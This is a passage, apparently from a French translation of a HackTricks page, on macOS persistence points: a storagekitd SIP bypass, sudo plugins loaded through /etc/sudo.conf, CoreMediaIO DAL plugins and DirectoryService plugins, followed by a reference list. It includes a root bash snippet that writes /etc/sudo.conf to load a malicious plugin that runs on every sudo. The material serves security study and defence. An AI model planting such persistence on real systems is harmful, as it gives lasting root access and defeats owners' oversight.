- Utile pour contourner le bac à sable : [🔴](https://emojipedia.org/large-red-circle) (privilèges root requis)
- Privilèges root requis ; le résultat **contourne SIP**. Versions de macOS concernées : **15.0–15.1**, corrigé dans **15.2**

#### <span class="translation-source-anchor" id="location-43"></span>Emplacement

- Déposez un bundle de système de fichiers dans **`/Library/Filesystems/`**.

#### <span class="translation-source-anchor" id="description--exploitation-29"></span>Description et exploitation

`storagekitd` détient le droit **`com.apple.rootless.install.heritable`** et a lancé les binaires des bundles de système de fichiers, qui ont hérité de cette capacité à contourner SIP **par héritage**. En installant un bundle de système de fichiers malveillant, un attaquant pouvait exécuter du code en contournant SIP afin d’installer des **extensions du noyau persistantes** ou d’écrire dans les répertoires `LaunchDaemon` protégés par SIP — une persistance qui perdure et contourne les protections habituelles.<sup>[[46]](#references)</sup> Apple a corrigé le problème dans macOS Sequoia 15.2.

### <span class="translation-source-anchor" id="sudo-plugins-etcsudoconf"></span>Greffons sudo (/etc/sudo.conf)

Analyse : [Écrire des greffons sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- Utile pour contourner le bac à sable : [🔴](https://emojipedia.org/large-red-circle) (nécessite les droits root pour écrire dans `/etc/sudo.conf`)
- Les droits root sont requis pour l’installation ; le greffon s’exécute ensuite à **chaque invocation de `sudo`** (dans le contexte setuid-root).

#### <span class="translation-source-anchor" id="location-44"></span>Emplacement

- **`/etc/sudo.conf`** — Les lignes `Plugin` chargent des objets partagés depuis **`/usr/libexec/sudo/`** (ou depuis un chemin absolu). Le fichier est absent par défaut (sudo utilise une stratégie intégrée) ; sa création constitue donc un point d’ancrage direct.

#### <span class="translation-source-anchor" id="description--exploitation-30"></span>Description et exploitation

`sudo` charge ses greffons de stratégie, d’approbation et d’audit depuis `/etc/sudo.conf`. Comme `sudo` est setuid-root, un greffon d’objet partagé malveillant s’exécute avec les **privilèges root chaque fois qu’un utilisateur lance `sudo`** — une persistance root durable qui permet également de voir chaque commande sudo.<sup>[[51]](#references)</sup> macOS est livré avec sudo 1.9.x, qui prend en charge l’API de greffons.

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### <span class="translation-source-anchor" id="coremediaio-dal-plug-ins"></span>Greffons DAL CoreMediaIO

Analyse : [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
Exemple minimal : [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **Mécanisme hérité :** Obsolète depuis macOS 12.3. macOS 14.1 et versions ultérieures désactivent par défaut les anciens greffons vidéo. L’utilisateur doit rétablir la prise en charge vidéo héritée depuis la Récupération avant que cette méthode puisse fonctionner ; un répertoire accessible en écriture ne suffit pas. [Les consignes d’assistance actuelles d’Apple](https://support.apple.com/en-us/108387).
- Les droits root sont requis pour écrire dans le répertoire des greffons. Toute exécution de code dépend d’un client compatible qui charge encore les greffons DAL ; ce mécanisme n’a pas été testé à l’exécution sous macOS 26.

#### <span class="translation-source-anchor" id="location-45"></span>Emplacement

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - Droits root requis
  - **Déclenchement :** Un client d’appareil photo compatible recense les appareils **après le rétablissement de la prise en charge héritée**. La validation de la bibliothèque du client peut bloquer un greffon tiers.

#### <span class="translation-source-anchor" id="description--exploitation-31"></span>Description et exploitation

Les greffons **DAL** (couche d’abstraction des appareils) de CoreMediaIO étaient chargés en processus par certaines applications de caméra. La présentation des [extensions de caméra](https://developer.apple.com/videos/play/wwdc2022/10022/) d’Apple indique précisément que les anciens plug-ins DAL ne **fonctionnaient pas** avec FaceTime, QuickTime Player ou Photo Booth, et que de nombreux autres clients appliquent la validation des bibliothèques. Les extensions modernes [Core Media I/O](https://developer.apple.com/documentation/coremediaio) s’exécutent hors processus et utilisent un modèle distinct d’installation et d’approbation. La technique historique en processus ne signifie pas qu’il existe un contournement général de TCC pour la caméra sur les versions actuelles de macOS.<sup>[[53]](#references)[[54]](#references)</sup>

Observation en lecture seule sur macOS 26 : `/Library/CoreMediaIO/Plug-Ins/DAL` existe et appartient à root. La prise en charge des anciens plug-ins et leur chargement par un client n’ont pas été vérifiés.

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Plug-ins de Directory Service

Présentation : [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **Mécanisme ancien et conditionnel :** Nécessite un accès root pour l’installation ainsi qu’un plug-in réellement configuré et chargé. L’API des plug-ins DirectoryService est obsolète ; consultez la configuration Open Directory du Mac concerné avant de considérer cela comme un déclencheur au démarrage.

#### <span class="translation-source-anchor" id="location-46"></span>Emplacement

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - Accès root requis
  - **Déclencheur :** `dspluginhelperd` charge un plug-in admissible configuré lorsque Open Directory en a besoin. Le [guide d’Apple sur l’environnement d’exécution des plug-ins](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) indique que les plug-ins non configurés pour se lancer au démarrage peuvent être chargés à la demande lorsque leur nœud est ouvert.

#### <span class="translation-source-anchor" id="description--exploitation-32"></span>Description et exploitation

`dspluginhelperd` prend en charge les anciens bundles de plug-ins DirectoryService. Un plug-in malveillant peut constituer une voie d’exécution privilégiée lorsque l’ancien plug-in est accepté et activé ; cette voie est distincte de PAM et des plug-ins d’autorisation. La présence du répertoire ne prouve pas qu’un plug-in nouvellement écrit s’exécutera au prochain démarrage. Les pages de manuel locales d’Apple `dspluginhelperd(8)` et `opendirectoryd(8)` sous macOS 26.5 répertorient toujours le processus auxiliaire et cet ancien mécanisme.<sup>[[53]](#references)</sup>

Observation en lecture seule sur macOS 26 : `/Library/DirectoryServices/PlugIns` et `/usr/libexec/dspluginhelperd` existent. Aucun plug-in n’a été installé, configuré ni chargé pendant ce test.

## <span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>Techniques et outils de persistance

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [2025, l’année des voleurs d’informations](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [Au-delà des bons vieux LaunchAgents - 1 - Fichiers de démarrage du shell](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [Au-delà des bons vieux LaunchAgents - 18 - X11 et XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [Au-delà des bons vieux LaunchAgents - 21 - Applications rouvertes](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [Au-delà des bons vieux LaunchAgents - 20 - Préférences du Terminal](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [Au-delà des bons vieux LaunchAgents - 13 - Plug-ins audio](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Modules d’extension Audio Unit (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [Au-delà des bons vieux LaunchAgents - 12 - Modules QuickLook](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [Au-delà des bons vieux LaunchAgents - 22 - LoginHook et LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [Au-delà des bons vieux LaunchAgents - 4 - tâches cron](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [Au-delà des bons vieux LaunchAgents - 2 - démarrage d’iTerm2](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [Au-delà des bons vieux LaunchAgents - 7 - modules xbar](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [Au-delà des bons vieux LaunchAgents - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [Au-delà des bons vieux LaunchAgents - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [Au-delà des bons vieux LaunchAgents - 3 - éléments d’ouverture de session](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [Au-delà des bons vieux LaunchAgents - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [Au-delà des bons vieux LaunchAgents - 24 - actions de dossier](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [Actions de dossier pour assurer la persistance sur macOS (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [Au-delà des bons vieux LaunchAgents - 27 - raccourcis du Dock](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [Au-delà des bons vieux LaunchAgents - 17 - sélecteurs de couleurs](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [Au-delà des bons vieux LaunchAgents - 26 - modules de synchronisation Finder](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [Analyse de la persistance de « Mac File Opener » (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [Au-delà des bons vieux LaunchAgents - 16 - économiseur d’écran](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [Préserver votre accès : économiseurs d’écran pour la persistance sur macOS (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [Au-delà des bons vieux LaunchAgents - 11 - importateurs Spotlight](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [Au-delà des bons vieux LaunchAgents - 9 - volet de préférences](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [Au-delà des bons vieux LaunchAgents - 19 - scripts périodiques](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [Au-delà des bons vieux LaunchAgents - 5 - modules d’authentification enfichables (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [Au-delà des bons vieux LaunchAgents - 28 - modules d’autorisation](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [Vol persistant d’identifiants avec des modules d’autorisation (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [Au-delà des bons vieux LaunchAgents - 30 - Le fichier de configuration man - man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [Au-delà des bons vieux LaunchAgents - 25 - Modules Apache2](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [Au-delà des bons vieux LaunchAgents - 31 - Cadre d’audit BSM](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [Au-delà des bons vieux LaunchAgents - 23 - emond, le démon de surveillance des événements](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [Au-delà des bons vieux LaunchAgents - 29 - amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [Au-delà des bons vieux LaunchAgents - 15 - xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [Au-delà des bons vieux LaunchAgents - 10 - Fichiers de script d’application](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [Au-delà des bons vieux LaunchAgents - 32 - Modules d’extension des vignettes du Dock](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [Au-delà des bons vieux LaunchAgents - 33 - Widgets](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [Au-delà des bons vieux LaunchAgents - 34 - Tâches de démarrage de launchd](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [Au-delà des bons vieux LaunchAgents - 35 - Persistance via la NVRAM (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [Utiliser le courrier électronique pour assurer la persistance sous OS X (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Modification suspecte du fichier plist des règles d’Apple Mail (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [Profils malveillants : l’une des menaces les plus sérieuses pour les Mac (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [L’art des logiciels malveillants pour Mac, vol. 1 - Chap. 0x2 Persistance (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [Analyse de CVE-2024-44243, un contournement de SIP de macOS via des extensions de noyau (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [Exécution de code à distance et exfiltration de jetons API via les fichiers de projet Claude Code (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [Nouvelle vulnérabilité dans GitHub Copilot et Cursor : porte dérobée dans le fichier de règles (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome - Méthodes d’installation alternatives (extensions externes)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [Supprimer ExtensionInstallForcelist dans Chrome sur Mac (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [À propos de l’écriture de modules d’extension Sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [Exploitation à distance des Mac via des schémas d’URL personnalisés (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [Deux astuces de persistance macOS exploitant des modules d’extension (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [Exemple minimal DAL de CoreMediaIO (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight : analyse d’une vulnérabilité macOS TCC basée sur Spotlight (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Documentation du module Python `site` (.pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [De Spotlight à Apple Intelligence — Exploiter une vulnérabilité zero-day pour voler les données qui alimentent l’IA de macOS](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — Fichiers de configuration au démarrage des paquets](https://peps.python.org/pep-0829/)
- [59] [Documentation de Python 3.15 `site` — points d’entrée au démarrage](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829 et fichiers `.start`](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
